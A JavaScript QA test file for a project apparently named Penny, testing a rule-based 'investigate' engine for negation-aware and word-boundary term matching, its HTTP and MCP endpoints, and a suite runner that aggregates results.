    assert.ok(!afterKeys.includes('__inv_probe_'), 'Probe room leaked into live state');

    const ca2 = rep.rules.find(r => r.rule_id === 'CA-2');
    assert.ok(ca2, 'Expected CA-2 rule report');
    const byId = new Map(ca2.findings.map(f => [f.room_id, f]));
    assert.strictEqual(byId.get('room-inv-gap').verdict, 'missingElementGap');
    assert.strictEqual(byId.get('room-inv-contra').verdict, 'contradictionAnomaly');
    assert.ok(byId.get('room-inv-ok').verdict === 'contradictionAnomaly' || byId.get('room-inv-ok').verdict === 'verifiedSupports');
    assert.ok(rep.cross_project_bridges.some(b => b.to_project === 'proj-inv-b' && b.to_room_id === 'room-inv-bridge-target'), 'Expected cross-project BRIDGES_TO analogy candidate');

    // Custom botany/chemistry lens verification including negation-aware matching
    Engine.create_fractal_room(state, {
      id: 'room-inv-plant-gap',
      project_id: 'proj-inv-a',
      title: 'Albino Fern Specimen',
      subject: 'Plant leaf tissue sample grown in dark chamber.',
      reason: 'Botany observation without chlorophyll.',
      human_approved: true
    });
    Engine.create_fractal_room(state, {
      id: 'room-inv-plant-ok',
      project_id: 'proj-inv-a',
      title: 'Healthy Green Fern Specimen',
      subject: 'Plant leaf tissue sample grown in sunlight.',
      reason: 'Botany observation with green chlorophyll.',
      human_approved: true
    });
    const customRep = Engine.investigate_rooms(state, {
      project_id: 'proj-inv-a',
      top: 10,
      custom_rules: [{
        id: 'BOT-1',
        name: 'Plants Contain Chlorophyll',
        anchor_terms: ['plant', 'leaf', 'chlorophyll', 'fern'],
        requirement_terms: ['green', 'chlorophyll', 'photosynthesis']
      }]
    });
    assert.strictEqual(customRep.ok, true);
    assert.strictEqual(customRep.lens.is_custom, true);
    const botGapHit = customRep.rules[0].findings.find(f => f.room_id === 'room-inv-plant-gap');
    const botOkHit = customRep.rules[0].findings.find(f => f.room_id === 'room-inv-plant-ok');
    assert.ok(botGapHit, 'Expected BOT-1 finding for albino plant specimen');
    assert.strictEqual(botGapHit.verdict, 'missingElementGap', '"without chlorophyll" must NOT count as requirementPresent');
    assert.ok(botOkHit, 'Expected BOT-1 finding for healthy plant specimen');
    assert.strictEqual(botOkHit.verdict, 'verifiedSupports');
    // Positive compound term "zero-egress" must still match cleanly
    const ca2Ok = byId.get('room-inv-ok');
    assert.ok(ca2Ok.matched_requirements.includes('zero-egress'), 'Compound positive term zero-egress must still match');

    // Short-word boundary regression: "target" / "evaluation" must NOT match "tar" / "eval"
    Engine.create_fractal_room(state, {
      id: 'room-inv-target-word',
      project_id: 'proj-inv-a',
      title: 'Target Evaluation Pipeline',
      subject: 'Target path evaluation and startup review.',
      reason: 'Verifies short-word trailing boundaries.',
      human_approved: true
    });
    const secRep = Engine.investigate_rooms(state, {
      lens: 'security-4-slot',
      project_id: 'proj-inv-a',
      top: 10
    });
    assert.strictEqual(secRep.ok, true);
    const sec2 = secRep.rules.find(r => r.rule_id === 'SEC-2');
    const targetHit = sec2.findings.find(f => f.room_id === 'room-inv-target-word');
    if (targetHit) {
      assert.strictEqual(targetHit.matched_anchors.includes('tar'), false, '"tar" must not match inside "target"');
      assert.strictEqual(targetHit.matched_anchors.includes('eval'), false, '"eval" must not match inside "evaluation"');
      assert.strictEqual(targetHit.verdict, 'notApplicable');
    }

    const badRep = Engine.investigate_rooms(state, { lens: 'does-not-exist' });
    assert.strictEqual(badRep.ok, false);
    return `CA-2 + BOT-1 + read-only + ${rep.cross_project_bridges.length} bridge(s) ok`;
  });

  await s.runCheck('HTTP /api/console/investigate (GET+POST) & 50th MCP tool penny_investigate', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-inv-'));
    const stateFile = path.join(tmpDir, 'exocortex_console.json');
    const st = Engine.createInitialConsoleState();
    Engine.create_fractal_room(st, {
      id: 'room-http-inv-gap',
      title: 'Unsecured HTTP Server Worker',
      subject: 'HTTP server worker handles remote token requests.',
      reason: 'Intentionally lacks hardening terms.',
      human_approved: true
    });
    Engine.create_fractal_room(st, {
      id: 'room-http-inv-ok',
      title: 'Verified HTTP Auth Guard',
      subject: 'HTTP server enforces fail-closed allowlist guard and zero-egress lock.',
      reason: 'Contains hardening terms.',
      human_approved: true
    });
    fs.writeFileSync(stateFile, JSON.stringify(st, null, 2), 'utf8');
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_DATA_DIR: tmpDir,
        PENNY_STATE_FILE: stateFile,
        PENNY_AUTH_DISABLED: '1',
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_DISABLE_TUNNEL: '1'
      }),
      windowsHide: true,
      stdio: ['ignore', 'pipe', 'pipe']
    });
    const baseUrl = `http://127.0.0.1:${testPort}`;
    try {
      await waitForServerReady(baseUrl);
      const getRes = await httpRequestJson(`${baseUrl}/api/console/investigate?lens=code-architecture&top=6`, 'GET');
      assert.strictEqual(getRes.status, 200);
      assert.strictEqual(getRes.json.ok, true);
      const ca2Get = getRes.json.rules.find(r => r.rule_id === 'CA-2');
      assert.strictEqual(ca2Get.findings.find(f => f.room_id === 'room-http-inv-gap').verdict, 'missingElementGap');
      assert.strictEqual(ca2Get.findings.find(f => f.room_id === 'room-http-inv-ok').verdict, 'verifiedSupports');

      const postRes = await httpRequestJson(`${baseUrl}/api/console/investigate`, 'POST', {
        top: 6,
        custom_rules: [{
          id: 'POST-1',
          name: 'Token Guard Rule',
          anchor_terms: ['token', 'http'],
          requirement_terms: ['fail-closed', 'allowlist']
        }]
      });
      assert.strictEqual(postRes.status, 200);
      assert.strictEqual(postRes.json.ok, true);
      assert.strictEqual(postRes.json.lens.is_custom, true);
      assert.strictEqual(postRes.json.rules[0].findings.find(f => f.room_id === 'room-http-inv-gap').verdict, 'missingElementGap');

      const reqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_investigate', arguments: { lens: 'code-architecture', top: 6 } } })
      ].join('\n') + '\n';
      const mcpRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: reqs,
        encoding: 'utf8',
        timeout: 10000,
        windowsHide: true,
        env: Object.assign({}, process.env, { PENNY_DATA_DIR: tmpDir, PENNY_STATE_FILE: stateFile })
      });
      assert.strictEqual(mcpRes.status, 0, mcpRes.stderr);
      const lines = String(mcpRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolOut = JSON.parse(lines.find(m => m.id === 2).result.content[0].text);
      assert.strictEqual(toolOut.ok, true);
      const ca2Mcp = toolOut.rules.find(r => r.rule_id === 'CA-2');
      assert.strictEqual(ca2Mcp.findings.find(f => f.room_id === 'room-http-inv-gap').verdict, 'missingElementGap');
      assert.strictEqual(ca2Mcp.findings.find(f => f.room_id === 'room-http-inv-ok').verdict, 'verifiedSupports');

      // Direct-Firebase MCP offline fallback check (missing auth file -> graceful paired:false, exit 0)
      const fbHealthReqs = [
        JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } }),
        JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_health', arguments: {} } })
      ].join('\n') + '\n';
      const fbRes = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: fbHealthReqs,
        encoding: 'utf8',
        timeout: 15000,
        windowsHide: true,
        env: Object.assign({}, process.env, {
          PENNY_DATA_DIR: tmpDir,
          PENNY_STATE_FILE: stateFile,
          PENNY_MCP_FIREBASE_SYNC: '1',
          PENNY_WORKER_AUTH_FILE: path.join(tmpDir, 'does_not_exist_auth.json')
        })
      });
      assert.strictEqual(fbRes.status, 0, fbRes.stderr);
      const fbLines = String(fbRes.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const fbHealth = JSON.parse(fbLines.find(m => m.id === 2).result.content[0].text);
      assert.strictEqual(fbHealth.direct_firebase_mcp.enabled, true);
      assert.strictEqual(fbHealth.direct_firebase_mcp.paired, false);
      return 'HTTP GET+POST /api/console/investigate + MCP penny_investigate + direct_firebase_mcp fallback ok';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runAllTests() {
  const started = Date.now();
  const errorCodesSet = new Set();
  const warnings = [];

  const suites = {
    engine_invariants: await runEngineInvariantsSuite(errorCodesSet, warnings),
    persistence_sync: await runPersistenceSyncSuite(errorCodesSet, warnings),
    lean_verification: await runLeanVerificationSuite(errorCodesSet, warnings),
    server_and_connections: await runServerAndConnectionsSuite(errorCodesSet, warnings),
    flight_recorder_and_privacy: await runFlightRecorderAndPrivacySuite(errorCodesSet, warnings),
    fractal_rooms_and_mcp_builder: await runFractalRoomsAndMcpBuilderSuite(errorCodesSet, warnings),
    pc_cloud_worker: await runPcCloudWorkerSuite(errorCodesSet, warnings),
    section10_triangle_conformance: await runSection10TriangleConformanceSuite(errorCodesSet, warnings),
    urgency_completion_pull: await runUrgencyCompletionPullSuite(errorCodesSet, warnings),
    section11_and_build_pass: await runSection11AndBuildPassSuite(errorCodesSet, warnings),
    yaml_vision_and_atomic_mutation: await runYamlVisionAndAtomicMutationSuite(errorCodesSet, warnings),
    project_isolation_and_native_graph: await runProjectIsolationAndNativeGraphSuite(errorCodesSet, warnings),
    p1_p2_p3_hardening_bridge_and_sec13: await runP1P2P3HardeningBridgeAndSec13Suite(errorCodesSet, warnings),
    ste_compiler_and_formal_certification: await runSteCompilerAndCertificationSuite(errorCodesSet, warnings),
    phase1_ai_connection_and_hardening: await runPhase1AiAndHardeningSuite(errorCodesSet, warnings),
    dec28_diagnostics_locked_lean_and_gating: await runDec28DiagnosticsLockedLeanAndGatingSuite(errorCodesSet, warnings),
    p2p_testnet_and_graph_bolt: await runP2pTestnetAndGraphBoltSuite(errorCodesSet, warnings),
    swappable_storage_and_llm: await runSwappableStorageAndLlmSuite(errorCodesSet, warnings),
    v37_write_path_provenance_and_chat_ledger: await runV37WritePathAndChatLedgerSuite(errorCodesSet, warnings),
    node_topic_search: await runNodeTopicSearchSuite(errorCodesSet, warnings),
    semantic_similarity_and_mincut_split: await runSemanticSimilarityAndMincutSplitSuite(errorCodesSet, warnings),
    investigator_domain_lens: await runInvestigatorDomainLensSuite(errorCodesSet, warnings)
  };

  let passed = 0;
  let failed = 0;
  for (const suite of Object.values(suites)) {
    passed += suite.passed;
    failed += suite.failed;
  }

  return {
    ok: failed === 0,
    timestamp: new Date().toISOString(),
    duration_ms: Date.now() - started,
    passed,
    failed,
    warnings,
    error_codes: Array.from(errorCodesSet),
    suites
  };
}

module.exports = { runAllTests, findLocalLeanBinary };

if (require.main === module) {
  const pretty = process.argv.includes('--pretty');
  runAllTests()
    .then((report) => {
      if (pretty) {
        console.log(`Penny QA Suite: ${report.ok ? 'PASS' : 'FAIL'} (${report.passed} passed, ${report.failed} failed, ${report.warnings.length} warning(s)) in ${report.duration_ms}ms`);
        for (const [sName, sVal] of Object.entries(report.suites)) {
          console.log(`  [${sVal.ok ? 'PASS' : 'FAIL'}] ${sName} (${sVal.passed}/${sVal.passed + sVal.failed})`);
          for (const c of sVal.checks) {
            if (!c.ok) console.log(`    - FAIL ${c.name} [${c.code}]: ${c.error}`);
          }
        }
        for (const w of report.warnings) {
          console.log(`  [WARN] ${w.name} [${w.code}]: ${w.message}`);
        }
      } else {
        console.log(JSON.stringify(report, null, 2));
      }
      process.exit(report.ok ? 0 : 1);
    })
    .catch((err) => {
      console.error(err);
      process.exit(1);
    });
}
